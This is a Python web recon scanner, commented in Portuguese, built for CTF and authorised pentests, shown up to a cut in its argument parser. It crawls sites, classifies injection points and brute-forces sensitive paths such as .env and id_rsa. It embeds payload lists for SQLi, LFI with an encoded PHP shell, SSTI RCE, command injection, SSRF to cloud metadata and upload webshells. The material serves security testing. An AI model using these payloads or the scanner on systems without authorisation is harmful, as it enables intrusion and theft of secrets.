#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ctfscan - recon web + mapeamento de pontos de injecao para CTF / pentest autorizado

Estilo nuclei/nikto, porem focado em CTF: faz spider, acha URLs, parametros e
formularios, classifica ONDE da pra tentar XSS / SQLi / LFI / RCE / SSTI / etc.,
faz brute de diretorios/arquivos, faz fingerprint de tecnologia e sugere CVEs,
e confirma reflexao de parametros (surface real de XSS/SSTI).

Roda em Linux e Windows, Python 3.7+. Sem dependencias externas (so stdlib).

Uso rapido:
    python ctfscan.py http://alvo:porta/
    python ctfscan.py http://alvo/ --full
    python ctfscan.py http://alvo/ -o relatorio.json

!! Use SOMENTE contra alvos que voce tem autorizacao para testar (CTF, lab, etc.) !!
"""

import argparse
import concurrent.futures
import html.parser
import json
import os
import re
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import defaultdict

VERSION = "1.0.0"

# ----------------------------------------------------------------------------
# Cores (desligadas automaticamente no Windows antigo / quando nao e um tty)
# ----------------------------------------------------------------------------
class C:
    enabled = True

    @classmethod
    def setup(cls, force=False):
        if force:
            cls.enabled = True
            return
        if os.environ.get("NO_COLOR"):
            cls.enabled = False
            return
        if not sys.stdout.isatty():
            cls.enabled = False
            return
        if os.name == "nt":
            # tenta habilitar ANSI no Windows 10+
            try:
                import ctypes
                k = ctypes.windll.kernel32
                k.SetConsoleMode(k.GetStdHandle(-11), 7)
            except Exception:
                cls.enabled = False

    @classmethod
    def c(cls, text, code):
        if not cls.enabled:
            return text
        return "\033[%sm%s\033[0m" % (code, text)


def red(s):    return C.c(s, "91")
def green(s):  return C.c(s, "92")
def yellow(s): return C.c(s, "93")
def blue(s):   return C.c(s, "94")
def mag(s):    return C.c(s, "95")
def cyan(s):   return C.c(s, "96")
def bold(s):   return C.c(s, "1")
def dim(s):    return C.c(s, "2")


def banner():
    print(cyan(r"""
   ___ _____ _____
  / __|_   _|  ___|_ __ ___ __ _ _ _
 | (__  | | |  _| | '_/ -_) _/ _` | ' \   ctfscan v%s
  \___| |_| |_|   |_| \___\__\__,_|_||_|  recon web p/ CTF / pentest autorizado
""" % VERSION))
    print(dim("  Use apenas em alvos autorizados (CTF, laboratorios, pentest com escopo).\n"))


# ----------------------------------------------------------------------------
# Dicionarios de heuristica: nome de parametro -> tipos de vuln provaveis
# ----------------------------------------------------------------------------
PARAM_HINTS = {
    "sqli": {
        "names": ["id", "uid", "user_id", "userid", "pid", "cat", "category",
                  "cid", "item", "itemid", "product", "prod", "order", "sort",
                  "page_id", "news", "article", "post", "group", "gid", "num",
                  "select", "where", "query", "q", "search", "key", "report"],
        "why": "parametro costuma ir direto pra clausula SQL (WHERE/ORDER BY/LIMIT)",
    },
    "lfi": {
        "names": ["file", "filename", "path", "page", "include", "inc", "doc",
                  "document", "folder", "root", "pg", "style", "template",
                  "php_path", "load", "read", "view", "content", "download",
                  "dir", "show", "site", "lang", "language", "locale", "module"],
        "why": "parametro parece alimentar include()/readfile()/fopen() -> LFI/RFI/path traversal",
    },
    "xss": {
        "names": ["q", "s", "search", "query", "keyword", "kw", "name", "msg",
                  "message", "comment", "text", "title", "subject", "feedback",
                  "term", "return", "redirect_url", "email", "firstname",
                  "lastname", "nick", "user", "username"],
        "why": "valor tende a ser refletido no HTML -> XSS refletido/armazenado",
    },
    "ssti": {
        "names": ["name", "template", "tpl", "msg", "message", "greeting",
                  "preview", "render", "content", "subject", "body"],
        "why": "valor pode cair num motor de template (Jinja2/Twig/FreeMarker) -> SSTI",
    },
    "rce": {
        "names": ["cmd", "command", "exec", "run", "ping", "host", "ip",
                  "query", "dns", "domain", "code", "func", "call", "system",
                  "process", "do", "action", "op", "option"],
        "why": "parametro pode chegar a system()/exec()/eval() -> command/code injection",
    },
    "ssrf": {
        "names": ["url", "uri", "link", "src", "source", "dest", "destination",
                  "redirect", "redir", "next", "return", "returnurl", "return_url",
                  "continue", "data", "reference", "site", "html", "domain",
                  "callback", "out", "image_url", "img", "load", "fetch", "feed",
                  "host", "port", "to", "proxy", "api", "webhook"],
        "why": "parametro aceita URL/host -> SSRF / open redirect / RFI",
    },
    "idor": {
        "names": ["id", "uid", "user", "account", "acct", "profile", "doc",
                  "document", "invoice", "order", "file", "number", "no",
                  "key", "token", "ref", "object", "record"],
        "why": "identificador direto de objeto -> IDOR / broken access control (troque o valor)",
    },
    "upload": {
        "names": ["file", "upload", "image", "img", "avatar", "attachment",
                  "photo", "document", "import", "media"],
        "why": "campo de upload -> teste bypass de extensao/mime, webshell, path traversal no nome",
    },
    "auth": {
        "names": ["user", "username", "login", "email", "pass", "password",
                  "passwd", "pwd", "token", "auth", "session", "sid", "jwt",
                  "apikey", "api_key", "access_token", "secret", "role", "admin",
                  "is_admin", "debug", "test"],
        "why": "campo de autenticacao/estado -> bruteforce, SQLi em login, manipulacao de role/flag",
    },
}

# payloads de exemplo por tipo (so pra orientar os testes manuais)
PAYLOAD_HINTS = {
    "sqli": [
        "'",  "''", "`", "' OR '1'='1", "' OR 1=1-- -", "1 AND 1=1", "1 AND 1=2",
        "1' ORDER BY 1-- -", "' UNION SELECT NULL-- -", "1;WAITFOR DELAY '0:0:5'--",
        "sqlmap -u 'URL' --batch --dbs  (confirmado o ponto)",
    ],
    "lfi": [
        "../../../../etc/passwd", "....//....//etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd%00",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=config.php",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        "expect://id", "..\\..\\..\\windows\\win.ini  (alvo Windows)",
    ],
    "xss": [
        "<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>",
        "'><svg onload=alert(1)>", "javascript:alert(1)",
        "{{7*7}}  (se virar 49 -> SSTI, nao XSS)",
        "</textarea><script>alert(1)</script>",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}",
        "{{config}}", "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{''.__class__.__mro__[1].__subclasses__()}}  (Jinja2)",
    ],
    "rce": [
        "; id", "| id", "|| id", "`id`", "$(id)", "& whoami", "%0aid",
        "; sleep 5", "127.0.0.1; cat flag.txt", "| type flag.txt  (Windows)",
    ],
    "ssrf": [
        "http://127.0.0.1:80/", "http://localhost/admin",
        "http://169.254.169.254/latest/meta-data/  (cloud metadata)",
        "file:///etc/passwd", "gopher://127.0.0.1:6379/_", "dict://127.0.0.1:11211/",
        "http://[::1]/", "http://0.0.0.0:8080/",
    ],
    "idor": [
        "troque o id por valores vizinhos (1,2,3.. ou +-1)",
        "troque UUID por de outro usuario", "acesse recurso sem seu token/sessao",
        "mude metodo HTTP (GET->POST/PUT) e content-type",
    ],
    "upload": [
        "shell.php / shell.phtml / shell.php5 / shell.pHp",
        "shell.php.jpg / shell.jpg (magic bytes) / .htaccess custom",
        "Content-Type: image/png com corpo php", "nome = ../../shell.php",
    ],
    "auth": [
        "admin:admin, admin:password, root:root (credenciais default)",
        "SQLi no campo de login: admin'-- -",
        "altere role=user->admin, is_admin=0->1, debug=1",
        "JWT: alg=none, chave fraca (jwt_tool / hashcat)",
    ],
}

# ----------------------------------------------------------------------------
# Wordlist embutida p/ brute de diretorios e arquivos (foco CTF)
# ----------------------------------------------------------------------------
BUILTIN_WORDLIST = [
    # info / leak
    "robots.txt", "sitemap.xml", ".htaccess", ".htpasswd", "crossdomain.xml",
    "security.txt", ".well-known/security.txt", "humans.txt", "readme.txt",
    "README.md", "CHANGELOG.md", "LICENSE", "phpinfo.php", "info.php", "test.php",
    # vcs / backups
    ".git/", ".git/HEAD", ".git/config", ".gitignore", ".svn/", ".svn/entries",
    ".hg/", ".bzr/", ".DS_Store", "backup/", "backup.zip", "backup.tar.gz",
    "backup.sql", "db.sql", "database.sql", "dump.sql", "site.zip", "www.zip",
    "web.zip", "app.zip", "source.zip", "src.zip", "index.php.bak",
    "index.bak", "config.php.bak", "index.php~", "config.php.swp", ".index.php.swp",
    # config / secrets
    ".env", ".env.local", ".env.bak", "config.php", "config.inc.php", "configuration.php",
    "settings.php", "wp-config.php", "wp-config.php.bak", "database.yml",
    "credentials", "secrets.json", "config.json", "config.yml", "docker-compose.yml",
    "Dockerfile", ".aws/credentials", "id_rsa", ".ssh/id_rsa",
    # admin / paineis
    "admin/", "admin.php", "administrator/", "login", "login.php", "admin/login.php",
    "wp-admin/", "wp-login.php", "panel/", "cpanel/", "dashboard/", "manage/",
    "management/", "console/", "adminer.php", "phpmyadmin/", "pma/", "myadmin/",
    "server-status", "server-info", "manager/html",
    # app comum
    "api/", "api/v1/", "api/v2/", "graphql", "swagger/", "swagger-ui.html",
    "swagger.json", "openapi.json", "api-docs/", "actuator/", "actuator/health",
    "actuator/env", "metrics", "debug/", "test/", "dev/", "staging/", "old/",
    "backup_old/", "tmp/", "temp/", "uploads/", "upload/", "files/", "file/",
    "images/", "img/", "assets/", "static/", "data/", "logs/", "log/",
    "includes/", "include/", "inc/", "lib/", "vendor/", "node_modules/",
    "cgi-bin/", "private/", "secret/", "hidden/", "internal/",
    # ctf classicos
    "flag", "flag.txt", "flag.php", "flags.txt", "FLAG.txt", "user.txt",
    "root.txt", "secret.txt", "note.txt", "notes.txt", "todo.txt", "key",
    "key.txt", "shell.php", "cmd.php", "c99.php", "console",
]


# ----------------------------------------------------------------------------
# Base pequena de fingerprint -> dicas de CVE (curada, orienta pesquisa)
# ----------------------------------------------------------------------------
# cada entrada: regex (case-insensitive) -> lista de dicas
CVE_FINGERPRINTS = [
    (r"Apache/2\.4\.49",         ["CVE-2021-41773 (path traversal + RCE no Apache 2.4.49)"]),
    (r"Apache/2\.4\.50",         ["CVE-2021-42013 (bypass do fix 2.4.49, path traversal/RCE)"]),
    (r"Apache Tomcat",           ["Ghostcat CVE-2020-1938 (AJP 8009); teste tambem /manager/html creds default"]),
    (r"nginx/1\.(1[0-9]|20)\.",  ["verifique config de alias/merge_slashes e off-by-slash LFI"]),
    (r"PHP/5\.",                 ["PHP 5.x EOL: varios RCE/desserializacao; cheque phpinfo e versao exata"]),
    (r"PHP/7\.0",                ["PHP 7.0 EOL; cheque CVEs de versao exata"]),
    (r"OpenSSL/1\.0",            ["OpenSSL 1.0.x: Heartbleed CVE-2014-0160 (se <1.0.1g)"]),
    (r"WordPress",               ["enumere plugins/temas (wpscan); users em /?author=1; xmlrpc.php"]),
    (r"Joomla",                  ["CVE-2023-23752 (info leak /api/index.php/v1/config/application)"]),
    (r"Drupal",                  ["Drupalgeddon2 CVE-2018-7600 / CVE-2019-6340 (REST)"]),
    (r"Jenkins",                 ["cheque /script, CVE-2024-23897 (leitura arquivo via CLI)"]),
    (r"GitLab",                  ["CVE-2021-22205 (RCE via ExifTool, unauth)"]),
    (r"Confluence",              ["CVE-2022-26134 (OGNL RCE), CVE-2023-22527"]),
    (r"Spring",                  ["Spring4Shell CVE-2022-22965; cheque /actuator exposto"]),
    (r"Struts",                  ["CVE-2017-5638 (OGNL via Content-Type), S2-xxx"]),
    (r"phpMyAdmin",              ["cheque versao -> CVE-2018-12613 (LFI), creds root:root"]),
    (r"Grafana",                 ["CVE-2021-43798 (path traversal em /public/plugins/)"]),
    (r"Elasticsearch",          ["CVE-2015-1427 (Groovy RCE em versoes antigas), dados expostos :9200"]),
    (r"Werkzeug|Flask",          ["console do Werkzeug em /console (debug=on) -> RCE; teste SSTI (Jinja2)"]),
    (r"Express",                 ["cheque proto pollution, dados em /, headers X-Powered-By:Express"]),
    (r"Microsoft-IIS/",          ["cheque short-name 8.3 (IIS tilde), WebDAV, ASP.NET viewstate"]),
    (r"Jetty",                   ["cheque CVE-2021-28164/28169 (ambiguous paths)"]),
    (r"Node\.js|Express",        ["prototype pollution, SSRF, deserializacao"]),
    (r"Laravel",                 ["APP_DEBUG=true vaza .env; CVE-2021-3129 (Ignition RCE)"]),
    (r"Django",                  ["DEBUG=True vaza settings; cheque /admin"]),
]

SECURITY_HEADERS = [
    "content-security-policy", "x-frame-options", "x-content-type-options",
    "strict-transport-security", "referrer-policy", "permissions-policy",
]


# ----------------------------------------------------------------------------
# Cliente HTTP (urllib puro, com proxy env, cookies, timeout, insecure)
# ----------------------------------------------------------------------------
class HttpClient:
    def __init__(self, timeout=10, insecure=False, headers=None, cookie=None,
                 user_agent=None, proxy=None, delay=0.0):
        self.timeout = timeout
        self.delay = delay
        self.extra_headers = headers or {}
        if cookie:
            self.extra_headers["Cookie"] = cookie
        self.ua = user_agent or ("Mozilla/5.0 (compatible; ctfscan/%s)" % VERSION)

        ctx = None
        if insecure:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        handlers = []
        if ctx:
            handlers.append(urllib.request.HTTPSHandler(context=ctx))
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        # nao segue redirect automaticamente p/ enxergar 3xx no brute
        handlers.append(_NoRedirect())
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, url, method="GET", data=None):
        if self.delay:
            time.sleep(self.delay)
        headers = {"User-Agent": self.ua, "Accept": "*/*"}
        headers.update(self.extra_headers)
        body = None
        if data is not None:
            body = urllib.parse.urlencode(data).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(url, data=body, headers=headers, method=method)
        try:
            resp = self.opener.open(req, timeout=self.timeout)
            raw = resp.read()
            return Response(resp.getcode(), dict(resp.headers), raw, resp.geturl())
        except urllib.error.HTTPError as e:
            raw = b""
            try:
                raw = e.read()
            except Exception:
                pass
            return Response(e.code, dict(e.headers or {}), raw, url)
        except Exception as e:
            return Response(None, {}, b"", url, error=str(e))


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None  # nao segue; devolve o 3xx


class Response:
    def __init__(self, status, headers, body, url, error=None):
        self.status = status
        self.headers = {k.lower(): v for k, v in (headers or {}).items()}
        self.body = body or b""
        self.url = url
        self.error = error

    @property
    def text(self):
        try:
            return self.body.decode("utf-8", "replace")
        except Exception:
            return ""

    @property
    def length(self):
        return len(self.body)


# ----------------------------------------------------------------------------
# Parser de HTML: pega links, forms, inputs, comentarios
# ----------------------------------------------------------------------------
class PageParser(html.parser.HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.links = set()        # href/src/action
        self.forms = []           # dicts {action, method, inputs:[{name,type}]}
        self.comments = []        # comentarios HTML
        self._cur_form = None
        self.generator = None     # <meta name=generator>
        self.title = None
        self._in_title = False

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag in ("a", "link") and a.get("href"):
            self.links.add(a["href"])
        if tag in ("script", "img", "iframe", "source") and a.get("src"):
            self.links.add(a["src"])
        if tag == "form":
            self._cur_form = {
                "action": a.get("action", ""),
                "method": (a.get("method") or "GET").upper(),
                "inputs": [],
            }
        if tag in ("input", "textarea", "select") and self._cur_form is not None:
            self._cur_form["inputs"].append({
                "name": a.get("name", ""),
                "type": a.get("type", tag),
                "value": a.get("value", ""),
            })
        if tag == "input" and a.get("name") and self._cur_form is None:
            # input solto (fora de form) ainda e util
            pass
        if tag == "meta" and (a.get("name", "").lower() == "generator"):
            self.generator = a.get("content")
        if tag == "title":
            self._in_title = True

    def handle_endtag(self, tag):
        if tag == "form" and self._cur_form is not None:
            self.forms.append(self._cur_form)
            self._cur_form = None
        if tag == "title":
            self._in_title = False

    def handle_data(self, data):
        if self._in_title and data.strip():
            self.title = (self.title or "") + data.strip()

    def handle_comment(self, data):
        d = data.strip()
        if d:
            self.comments.append(d)


# ----------------------------------------------------------------------------
# Scanner principal
# ----------------------------------------------------------------------------
class Scanner:
    def __init__(self, target, http, max_depth=2, max_pages=150, threads=20,
                 wordlist=None, do_dirs=True, do_reflect=True, verbose=False):
        self.target = target.rstrip("/") + "/" if not target.endswith("/") else target
        self.http = http
        self.max_depth = max_depth
        self.max_pages = max_pages
        self.threads = threads
        self.wordlist = wordlist or BUILTIN_WORDLIST
        self.do_dirs = do_dirs
        self.do_reflect = do_reflect
        self.verbose = verbose

        p = urllib.parse.urlparse(self.target)
        self.scheme = p.scheme
        self.host = p.netloc
        self.base_path = p.path or "/"

        # estado
        self.visited = set()
        self.queue = []  # (url, depth)
        self.params = defaultdict(set)   # url_base -> set(param names)
        self.param_methods = {}          # (url_base, param) -> GET/POST
        self.forms_found = []            # {url, action, method, inputs}
        self.comments = []               # (url, comment)
        self.findings = []               # pontos de injecao
        self.dirs = []                   # {url, status, length, note}
        self.tech = set()
        self.cve_hints = []
        self.sec_headers_missing = []
        self.interesting = []            # achados diversos (git exposto, etc.)

    # ---- helpers ----
    def same_host(self, url):
        return urllib.parse.urlparse(url).netloc in ("", self.host)

    def norm(self, url, base):
        u = urllib.parse.urljoin(base, url)
        u, _frag = urllib.parse.urldefrag(u)
        return u

    def vlog(self, *a):
        if self.verbose:
            print(dim("  [.] " + " ".join(str(x) for x in a)))

    # ---- fase 1: crawl ----
    def crawl(self):
        print(bold(blue("[*] Crawling (spider) a partir de %s" % self.target)))
        self.queue.append((self.target, 0))
        # tenta robots/sitemap primeiro
        self._seed_robots()

        count = 0
        while self.queue and count < self.max_pages:
            url, depth = self.queue.pop(0)
            key = url.split("#")[0]
            if key in self.visited:
                continue
            self.visited.add(key)
            count += 1

            resp = self.http.request(url)
            if resp.error:
                self.vlog("erro", url, resp.error)
                continue
            self._record_url_params(url, "GET")
            if resp.status:
                self.vlog("%s %s (%dB)" % (resp.status, url, resp.length))

            ctype = resp.headers.get("content-type", "")
            if "html" not in ctype and "xml" not in ctype and resp.length > 0:
                continue

            self._fingerprint(resp)

            parser = PageParser()
            try:
                parser.feed(resp.text)
            except Exception:
                continue

            for cm in parser.comments:
                self.comments.append((url, cm))

            # forms
            for f in parser.forms:
                action = self.norm(f["action"] or url, url)
                self.forms_found.append({
                    "url": url, "action": action, "method": f["method"],
                    "inputs": f["inputs"],
                })
                base = action.split("?")[0]
                for inp in f["inputs"]:
                    if inp["name"]:
                        self.params[base].add(inp["name"])
                        self.param_methods[(base, inp["name"])] = f["method"]

            # links
            for link in parser.links:
                nu = self.norm(link, url)
                if not nu.startswith("http"):
                    continue
                if not self.same_host(nu):
                    continue
                self._record_url_params(nu, "GET")
                if depth < self.max_depth and nu.split("#")[0] not in self.visited:
                    self.queue.append((nu, depth + 1))

        print(green("[+] Crawl ok: %d paginas visitadas, %d URLs com parametros, %d formularios"
                     % (count, len([k for k in self.params if self.params[k]]), len(self.forms_found))))

    def _record_url_params(self, url, method):
        p = urllib.parse.urlparse(url)
        if not p.query:
            return
        base = url.split("?")[0]
        for name, _vals in urllib.parse.parse_qs(p.query, keep_blank_values=True).items():
            self.params[base].add(name)
            self.param_methods.setdefault((base, name), method)

    def _seed_robots(self):
        for f in ("robots.txt", "sitemap.xml"):
            u = urllib.parse.urljoin(self.target, f)
            r = self.http.request(u)
            if r.status == 200 and r.length:
                self.interesting.append({"url": u, "note": "%s acessivel (%dB) - leia os paths" % (f, r.length)})
                # extrai paths do robots
                if f == "robots.txt":
                    for line in r.text.splitlines():
                        m = re.match(r"(?i)\s*(?:dis)?allow\s*:\s*(\S+)", line)
                        if m and m.group(1) != "/":
                            path = m.group(1)
                            full = urllib.parse.urljoin(self.target, path.lstrip("/"))
                            if self.same_host(full):
                                self.queue.append((full, 1))
                if f == "sitemap.xml":
                    for loc in re.findall(r"<loc>(.*?)</loc>", r.text):
                        if self.same_host(loc):
                            self.queue.append((loc.strip(), 1))

    # ---- fase 2: fingerprint + cve ----
    def _fingerprint(self, resp):
        bag = []
        for h in ("server", "x-powered-by", "x-aspnet-version", "x-generator",
                  "via", "x-runtime", "x-drupal-cache", "x-varnish"):
            if h in resp.headers:
                bag.append("%s: %s" % (h, resp.headers[h]))
                self.tech.add(resp.headers[h])
        # cookies conhecidos
        setck = resp.headers.get("set-cookie", "")
        for marker, name in (("PHPSESSID", "PHP"), ("JSESSIONID", "Java/Tomcat"),
                             ("ASP.NET_SessionId", "ASP.NET"), ("laravel_session", "Laravel"),
                             ("ci_session", "CodeIgniter"), ("csrftoken", "Django"),
                             ("connect.sid", "Express/Node")):
            if marker in setck:
                self.tech.add(name)
                bag.append("cookie %s -> %s" % (marker, name))
        # generator meta ja e capturado no parse; cve match sobre tudo
        blob = " ".join(bag) + " " + setck + " " + resp.headers.get("server", "")
        for rx, hints in CVE_FINGERPRINTS:
            if re.search(rx, blob, re.I):
                for h in hints:
                    if h not in self.cve_hints:
                        self.cve_hints.append(h)
                        self.tech.add(rx.replace("\\", "").split("/")[0])

        # headers de seguranca ausentes (so uma vez, na raiz)
        if resp.url.rstrip("/") == self.target.rstrip("/") and not self.sec_headers_missing:
            for h in SECURITY_HEADERS:
                if h not in resp.headers:
                    self.sec_headers_missing.append(h)

    # ---- fase 3: classificar pontos de injecao ----
    def classify(self):
        print(bold(blue("[*] Classificando pontos de injecao")))
        for base in sorted(self.params):
            for pname in sorted(self.params[base]):
                method = self.param_methods.get((base, pname), "GET")
                types = self._classify_param(pname)
                reflected = None
                if self.do_reflect and method == "GET":
                    reflected = self._test_reflection(base, pname)
                    if reflected and "xss" not in types:
                        types.insert(0, "xss")
                self.findings.append({
                    "location": base,
                    "param": pname,
                    "method": method,
                    "vuln_types": types,
                    "reflected": reflected,
                })
        print(green("[+] %d pontos (parametro/campo) mapeados" % len(self.findings)))

    def _classify_param(self, name):
        low = name.lower()
        hits = []
        for vtype, info in PARAM_HINTS.items():
            for n in info["names"]:
                if low == n or n in low:
                    hits.append(vtype)
                    break
        # heuristica extra: qualquer parametro e candidato a XSS/SQLi
        if not hits:
            hits = ["xss", "sqli"]
        # ordena por relevancia (nome exato primeiro ja considerado)
        order = ["sqli", "lfi", "rce", "ssti", "ssrf", "xss", "idor", "upload", "auth"]
        return sorted(set(hits), key=lambda x: order.index(x) if x in order else 99)

    def _test_reflection(self, base, pname):
        marker = "ctfx%d" % (int(time.time()) % 100000)
        # preserva outros params se houver
        q = {pname: marker}
        url = base + ("&" if "?" in base else "?") + urllib.parse.urlencode(q)
        r = self.http.request(url)
        if r.error or not r.length:
            return None
        if marker in r.text:
            # verifica contexto bruto (sem encoding) -> indicio forte de XSS
            raw_ctx = marker in r.text
            return {"marker": marker, "reflected": True, "url": url}
        return None

    # ---- fase 4: brute de diretorios ----
    def dirbrute(self):
        if not self.do_dirs:
            return
        print(bold(blue("[*] Brute de diretorios/arquivos (%d entradas, %d threads)"
                         % (len(self.wordlist), self.threads))))
        # baseline p/ detectar "soft 404"
        baseline = self._baseline_404()

        def check(word):
            url = urllib.parse.urljoin(self.target, word)
            r = self.http.request(url)
            if r.error or r.status is None:
                return None
            if r.status in (404,):
                return None
            # soft-404: mesmo tamanho da pagina de erro customizada
            if baseline and r.status == 200 and baseline["len"] and \
               abs(r.length - baseline["len"]) < 16 and baseline["status"] == 200:
                return None
            if r.status in (200, 201, 202, 203, 204, 301, 302, 307, 308, 401, 403, 405, 500):
                note = ""
                loc = r.headers.get("location", "")
                if r.status in (301, 302, 307, 308) and loc:
                    note = "-> " + loc
                if r.status in (401, 403):
                    note = "(protegido - vale tentar bypass)"
                # achados criticos
                if any(k in word for k in (".git", ".env", ".svn", "config", "backup",
                                            ".sql", "id_rsa", "flag", "secret", "wp-config")):
                    self.interesting.append({
                        "url": url, "note": "ARQUIVO SENSIVEL (%s) %s" % (r.status, note or "")})
                return {"url": url, "status": r.status, "length": r.length, "note": note}
            return None

        results = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as ex:
            futs = {ex.submit(check, w): w for w in self.wordlist}
            for fut in concurrent.futures.as_completed(futs):
                res = fut.result()
                if res:
                    results.append(res)
                    self._print_dir_hit(res)
        self.dirs = sorted(results, key=lambda x: (x["status"], x["url"]))
        print(green("[+] Brute ok: %d caminhos respondendo" % len(self.dirs)))

    def _baseline_404(self):
        rnd = "ctf_nao_existe_%d_zzz" % (int(time.time()) % 99999)
        r = self.http.request(urllib.parse.urljoin(self.target, rnd))
        if r.status is None:
            return None
        return {"status": r.status, "len": r.length}

    def _print_dir_hit(self, res):
        s = res["status"]
        tag = "%d" % s
        if s == 200:
            tag = green(tag)
        elif s in (301, 302, 307, 308):
            tag = cyan(tag)
        elif s in (401, 403):
            tag = yellow(tag)
        elif s >= 500:
            tag = red(tag)
        print("    [%s] %s %s" % (tag, res["url"], dim(res["note"])))

    # ---- relatorio ----
    def report(self, json_path=None):
        print()
        print(bold(mag("=" * 70)))
        print(bold(mag("  RELATORIO - %s" % self.target)))
        print(bold(mag("=" * 70)))

        # tecnologias / cve
        if self.tech:
            print(bold("\n[ Tecnologias detectadas ]"))
            for t in sorted(self.tech):
                print("  - " + t)
        if self.cve_hints:
            print(bold(red("\n[ Dicas de CVE / exploits conhecidos ]")))
            for h in self.cve_hints:
                print("  " + red("!") + " " + h)

        # headers de seguranca
        if self.sec_headers_missing:
            print(bold("\n[ Headers de seguranca ausentes ]"))
            print("  " + ", ".join(self.sec_headers_missing))

        # achados sensiveis
        if self.interesting:
            print(bold(red("\n[ Achados sensiveis / interessantes ]")))
            seen = set()
            for i in self.interesting:
                k = i["url"]
                if k in seen:
                    continue
                seen.add(k)
                print("  " + red("!") + " %s  %s" % (i["url"], dim(i["note"])))

        # comentarios HTML (podem vazar dicas/flags em CTF)
        if self.comments:
            print(bold("\n[ Comentarios HTML encontrados (podem vazar dicas) ]"))
            for url, cm in self.comments[:15]:
                short = cm[:120] + ("..." if len(cm) > 120 else "")
                print("  " + dim(url) + "  ->  " + yellow(short))

        # pontos de injecao
        if self.findings:
            print(bold(blue("\n[ Pontos de injecao e testes sugeridos ]")))
            for f in self.findings:
                refl = ""
                if f["reflected"]:
                    refl = green("  [REFLETIDO - XSS/SSTI provavel]")
                print("\n  " + bold("%s" % f["location"]))
                print("    param: %s  (%s)%s" % (cyan(f["param"]), f["method"], refl))
                for vt in f["vuln_types"]:
                    why = PARAM_HINTS.get(vt, {}).get("why", "")
                    print("      -> %s  %s" % (bold(vt.upper()), dim(why)))
                # payloads do tipo mais provavel
                top = f["vuln_types"][0] if f["vuln_types"] else None
                if top and top in PAYLOAD_HINTS:
                    print("         payloads p/ %s:" % top.upper())
                    for pl in PAYLOAD_HINTS[top][:4]:
                        print("           " + dim(pl))

        # resumo de comandos externos uteis
        self._print_next_steps()

        # json
        if json_path:
            data = {
                "target": self.target,
                "generated": time.strftime("%Y-%m-%d %H:%M:%S"),
                "technologies": sorted(self.tech),
                "cve_hints": self.cve_hints,
                "security_headers_missing": self.sec_headers_missing,
                "interesting": self.interesting,
                "comments": [{"url": u, "comment": c} for u, c in self.comments],
                "injection_points": self.findings,
                "directories": self.dirs,
                "forms": self.forms_found,
            }
            with open(json_path, "w", encoding="utf-8") as fh:
                json.dump(data, fh, indent=2, ensure_ascii=False)
            print(green("\n[+] Relatorio JSON salvo em: %s" % json_path))

    def _print_next_steps(self):
        print(bold(blue("\n[ Proximos passos sugeridos (ferramentas externas) ]")))
        t = self.target
        steps = []
        # dir brute mais profundo
        steps.append("ffuf -u %sFUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc all -fc 404" % t)
        steps.append("feroxbuster -u %s -x php,txt,bak,zip" % t)
        # vhost / subdominio em CTF
        steps.append("gobuster vhost -u %s -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt" % t)
        # params
        if any("sqli" in f["vuln_types"] for f in self.findings):
            ex = next((f for f in self.findings if "sqli" in f["vuln_types"]), None)
            if ex:
                sep = "&" if "?" in ex["location"] else "?"
                steps.append("sqlmap -u '%s%s%s=1' --batch --level=5 --risk=3 --dbs" % (ex["location"], sep, ex["param"]))
        # nikto / nuclei
        steps.append("nuclei -u %s -severity low,medium,high,critical" % t)
        steps.append("nikto -h %s" % t)
        # git exposto
        if any(".git" in i["url"] for i in self.interesting):
            steps.append("git-dumper %s.git/ ./dump   # .git exposto!" % t)
        for s in steps:
            print("  $ " + s)


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------
def load_wordlist(path):
    words = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            w = line.strip()
            if w and not w.startswith("#"):
                words.append(w)
    return words


def parse_headers(items):
    h = {}
    for it in items or []:
        if ":" in it:
            k, v = it.split(":", 1)
            h[k.strip()] = v.strip()
    return h


def main():
    ap = argparse.ArgumentParser(
        description="ctfscan - recon web e mapeamento de pontos de injecao para CTF / pentest autorizado",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""exemplos:
  python ctfscan.py http://10.10.10.10/
  python ctfscan.py http://alvo:8080/ --full -o out.json
  python ctfscan.py http://alvo/ --no-dirs --depth 3
  python ctfscan.py https://alvo/ --insecure -H 'Authorization: Bearer xxx' --cookie 'PHPSESSID=abc'
  python ctfscan.py http://alvo/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
""")
    ap.add_argument("target", help="URL alvo (ex: http://10.10.10.10/)")
    ap.add_argument("-o", "--output", help="salva relatorio em JSON")
    ap.add_argument("-w", "--wordlist", help="wordlist custom p/ brute de diretorios")
    ap.add_argument("--depth", type=int, default=2, help="profundidade do spider (padrao 2)")
    ap.add_argument("--max-pages", type=int, default=150, help="maximo de paginas no spider (padrao 150)")
    ap.add_argument("-t", "--threads", type=int, default=20, help="threads do brute (padrao 20)")
    ap.add_argument("--timeout", type=int, default=10, help="timeout por request em s (padrao 10)")
    ap.add_argument("--delay", type=float, default=0.0, help="delay entre requests em s (anti rate-limit)")
    ap.add_argument("--no-dirs", action="store_true", help="nao faz brute de diretorios")
